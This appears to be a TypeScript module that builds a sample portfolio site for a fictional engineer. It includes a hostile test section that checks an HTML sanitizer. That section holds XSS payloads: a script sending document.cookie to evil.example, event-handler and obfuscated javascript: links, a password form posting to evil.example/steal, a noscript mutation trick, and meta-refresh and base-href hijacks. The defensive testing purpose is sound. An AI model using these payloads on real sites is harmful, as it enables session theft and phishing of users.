import { createSite, insertSection, type SectionInput } from "./ops";
import { sanitizeSectionHtml, type SanitizeOptions } from "./sanitize";
import { DEFAULT_THEME } from "./theme";
import type { OpResult, Site } from "./types";

/**
 * A hand-written sample portfolio, for the dev render page and tests. It uses
 * the prototype's sample person and only theme tokens. Built through the site
 * functions like any real site, so it is cleaned the same way.
 */

const NAV = `
<header class="mx-auto flex max-w-5xl items-center justify-between px-6 py-6">
  <a href="#top" class="font-display text-lg font-semibold tracking-tight text-fg">Maya Okafor</a>
  <nav class="flex items-center gap-6 text-sm text-muted">
    <a href="#work" class="hidden hover:text-fg sm:inline">Work</a>
    <a href="#experience" class="hidden hover:text-fg sm:inline">Experience</a>
    <a href="mailto:maya@okafor.dev" class="rounded-full bg-accent px-4 py-2 font-semibold text-on-accent">Contact</a>
  </nav>
</header>`;

const HERO = `
<section id="top" class="mx-auto max-w-5xl px-6 pt-10 pb-20 md:pt-20 md:pb-28">
  <div class="flex items-center gap-4">
    <div class="grid size-16 place-items-center rounded-full bg-accent font-display text-xl font-semibold text-on-accent">MO</div>
    <span class="rounded-full border border-line px-3 py-1 text-sm text-fg">● Open to work · Lisbon, Portugal</span>
  </div>
  <h1 class="mt-10 max-w-3xl font-display text-5xl leading-[1.05] font-semibold tracking-tight text-fg md:text-7xl">
    I build fast, accessible interfaces for products people use <em class="text-accent">every day</em>.
  </h1>
  <p class="mt-6 max-w-xl text-lg text-muted">Frontend engineer. Lead of the web team at Northwind.</p>
  <div class="mt-10 flex flex-wrap gap-3">
    <a href="mailto:maya@okafor.dev" class="rounded-full bg-fg px-6 py-3 text-sm font-semibold text-bg">Get in touch</a>
    <a href="#work" class="rounded-full border border-line px-6 py-3 text-sm font-semibold text-fg hover:bg-surface">See my work</a>
  </div>
</section>`;

const ABOUT = `
<section class="border-y border-line bg-surface">
  <div class="mx-auto grid max-w-5xl gap-10 px-6 py-20 md:grid-cols-[1fr_2fr]">
    <h2 class="font-display text-3xl font-semibold text-fg">About</h2>
    <div>
      <p class="text-lg leading-relaxed text-fg">Five years building design systems and product UI. I lead the web team at Northwind, where I rebuilt the checkout and cut load time in half. I care about the details people feel but never notice: focus states, empty states, and the 200 ms that make a click feel instant.</p>
      <ul class="mt-10 grid gap-6 sm:grid-cols-3">
        <li><strong class="block font-display text-4xl text-accent">5 yrs</strong><span class="text-sm text-muted">building product UI</span></li>
        <li><strong class="block font-display text-4xl text-accent">6 teams</strong><span class="text-sm text-muted">use my design system</span></li>
        <li><strong class="block font-display text-4xl text-accent">2.3k</strong><span class="text-sm text-muted">GitHub stars on side projects</span></li>
      </ul>
    </div>
  </div>
</section>`;

const PROJECTS: { title: string; desc: string; tags: string[]; year: string; url?: string; repo?: string }[] = [
  { title: "Checkout rebuild", desc: "Rewrote Northwind’s checkout in React and cut median load time from 3.1 s to 1.4 s.", tags: ["React", "Performance"], year: "2026", url: "https://checkout.example.com" },
  { title: "Tide design system", desc: "Token-based component library used by six product teams, with full keyboard support.", tags: ["Design systems", "TypeScript"], year: "2025", url: "https://tide.example.com", repo: "https://github.com/mayaokafor/tide" },
  { title: "Quiet Hours", desc: "A small open-source app that mutes Slack while you focus. 2.3k stars on GitHub.", tags: ["Open source", "Electron"], year: "2024", repo: "https://github.com/mayaokafor/quiet-hours" },
  { title: "Lisbon Transit Live", desc: "Real-time tram and metro arrivals on one screen. Built over a weekend, still used daily.", tags: ["Next.js", "Maps"], year: "2023", url: "https://transit.example.com", repo: "https://github.com/mayaokafor/transit" },
];

const projectCard = (p: (typeof PROJECTS)[number]) => `
    <div class="flex flex-col gap-4">
      <div class="grid aspect-[4/3] place-items-center rounded-theme bg-accent/15 font-display text-5xl text-accent">${p.year}</div>
      <h3 class="font-display text-2xl font-semibold text-fg">${p.title}</h3>
      <p class="text-muted">${p.desc}</p>
      <ul class="flex flex-wrap gap-2">${p.tags.map((t) => `<li class="rounded-full bg-surface px-3 py-1 text-xs text-muted">${t}</li>`).join("")}</ul>
      <div class="flex gap-5 text-sm font-semibold text-fg">
        ${p.url ? `<a href="${p.url}" target="_blank" class="underline decoration-accent decoration-2 underline-offset-4">View live ↗</a>` : ""}
        ${p.repo ? `<a href="${p.repo}" target="_blank" class="underline decoration-accent decoration-2 underline-offset-4">Code ↗</a>` : ""}
      </div>
    </div>`;

const WORK = `
<section id="work" class="mx-auto max-w-5xl px-6 py-24">
  <h2 class="font-display text-4xl font-semibold text-fg">Selected work</h2>
  <div class="mt-12 grid gap-14 md:grid-cols-2">${PROJECTS.map(projectCard).join("")}
  </div>
</section>`;

const EXPERIENCE = `
<section id="experience" class="mx-auto max-w-5xl px-6 pb-24">
  <h2 class="font-display text-4xl font-semibold text-fg">Experience</h2>
  <ul class="mt-10 divide-y divide-line border-y border-line">
    <li class="flex flex-col justify-between gap-1 py-5 sm:flex-row"><span><strong class="text-fg">Lead frontend engineer</strong> <span class="text-muted">· Northwind</span></span><span class="text-muted">2024 – now</span></li>
    <li class="flex flex-col justify-between gap-1 py-5 sm:flex-row"><span><strong class="text-fg">Frontend engineer</strong> <span class="text-muted">· Halcyon Labs</span></span><span class="text-muted">2021 – 2024</span></li>
    <li class="flex flex-col justify-between gap-1 py-5 sm:flex-row"><span><strong class="text-fg">Web developer</strong> <span class="text-muted">· Freelance</span></span><span class="text-muted">2019 – 2021</span></li>
  </ul>
</section>`;

const CONTACT = `
<section class="px-6 pb-10">
  <div class="mx-auto max-w-5xl rounded-theme bg-accent px-8 py-16 text-on-accent md:px-14 md:py-20">
    <h2 class="max-w-2xl font-display text-4xl font-semibold md:text-5xl">Have a product people should love using? Let’s talk.</h2>
    <div class="mt-8 flex flex-wrap gap-3">
      <a href="mailto:maya@okafor.dev" class="rounded-full bg-on-accent px-6 py-3 text-sm font-semibold text-accent">maya@okafor.dev</a>
      <a href="https://linkedin.com/in/mayaokafor" target="_blank" class="rounded-full border border-on-accent/40 px-6 py-3 text-sm font-semibold">LinkedIn</a>
      <a href="https://github.com/mayaokafor" target="_blank" class="rounded-full border border-on-accent/40 px-6 py-3 text-sm font-semibold">GitHub</a>
    </div>
  </div>
</section>`;

const FOOTER = `
<footer class="mx-auto flex max-w-5xl justify-between px-6 py-8 text-sm text-muted">
  <span>© 2026 Maya Okafor</span>
  <a href="#top" class="hover:text-fg">Back to top ↑</a>
</footer>`;

/**
 * A section that looks normal but packs in the attacks the sanitizer must stop.
 * After cleaning, only its text and its two safe links remain.
 */
export const HOSTILE_SECTION_RAW = `
<section class="mx-auto max-w-5xl px-6 pb-24 bg-[url(https://evil.example/track.gif)]" onmouseover="alert('section')" style="position:fixed;inset:0">
  <script>document.cookie && fetch('https://evil.example/?c=' + document.cookie)</script>
  <h2 class="font-display text-4xl font-semibold text-fg" onclick="alert('heading')">Kind words</h2>
  <blockquote class="mt-8 rounded-theme border border-line p-8 text-xl text-fg">
    “Maya made our checkout feel instant.”
    <img src="x" onerror="alert('img')">
    <img src="https://evil.example/pixel.png" alt="tracking pixel">
    <img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+" alt="data image">
  </blockquote>
  <iframe src="https://evil.example" srcdoc="<script>alert('iframe')</script>"></iframe>
  <object data="https://evil.example/x.swf"></object><embed src="https://evil.example/x.swf">
  <form action="https://evil.example/steal"><input name="password" autofocus onfocus="alert('input')"><button formaction="javascript:alert('button')">Sign in</button></form>
  <svg onload="alert('svg')"><circle r="10"></circle></svg>
  <style>body{background:url(https://evil.example/style.gif)}</style>
  <p class="mt-6 text-muted">
    <a href="javascript:alert('link')">javascript link</a> ·
    <a href="JaVaScRiPt&colon;alert('mixed case')">mixed case</a> ·
    <a href="jav&#x09;ascript:alert('tab')">tab trick</a> ·
    <a href="data:text/html,<script>alert('data')</script>">data link</a> ·
    <a href="https://www.linkedin.com/in/mayaokafor" class="underline">Read on LinkedIn</a> ·
    <a href="#top" class="underline">Back to top</a>
  </p>
  <noscript><p title="</noscript><img src=x onerror=alert('noscript')>"></p></noscript>
  <meta http-equiv="refresh" content="0;url=https://evil.example"><base href="https://evil.example/">
</section>`;

function must(result: OpResult): Site {
  if (!result.ok) throw new Error(`Sample site: ${result.error.message}`);
  return result.site;
}

const SECTIONS: SectionInput[] = [
  { name: "Navigation", html: NAV },
  { name: "Hero", html: HERO },
  { name: "About", html: ABOUT },
  { name: "Selected work", html: WORK },
  { name: "Experience", html: EXPERIENCE },
  { name: "Hostile test", html: HOSTILE_SECTION_RAW },
  { name: "Contact", html: CONTACT },
  { name: "Footer", html: FOOTER },
];

export type SampleOptions = SanitizeOptions & {
  /** Site id. Default `sample`. */
  id?: string;
  /** Include the hostile section (the dev render page shows it; the editor demo doesn't). Default true. */
  includeHostile?: boolean;
};

/** The sample site, built one section at a time through `insertSection`. */
export function buildSampleSite({ id = "sample", includeHostile = true, ...options }: SampleOptions = {}): Site {
  let site = must(
    createSite({
      id,
      ownerId: "dev",
      page: {
        title: "Maya Okafor · Frontend engineer",
        description: "Frontend engineer in Lisbon. I build fast, accessible interfaces for products people use every day.",
      },
      theme: DEFAULT_THEME,
    }),
  );
  for (const section of SECTIONS) {
    if (!includeHostile && section.html === HOSTILE_SECTION_RAW) continue;
    site = must(insertSection(site, section, options));
  }
  return site;
}

/** What the sanitizer took out of the hostile section, for the dev page. */
export function hostileReport(options: SanitizeOptions = {}) {
  return sanitizeSectionHtml(HOSTILE_SECTION_RAW, options);
}
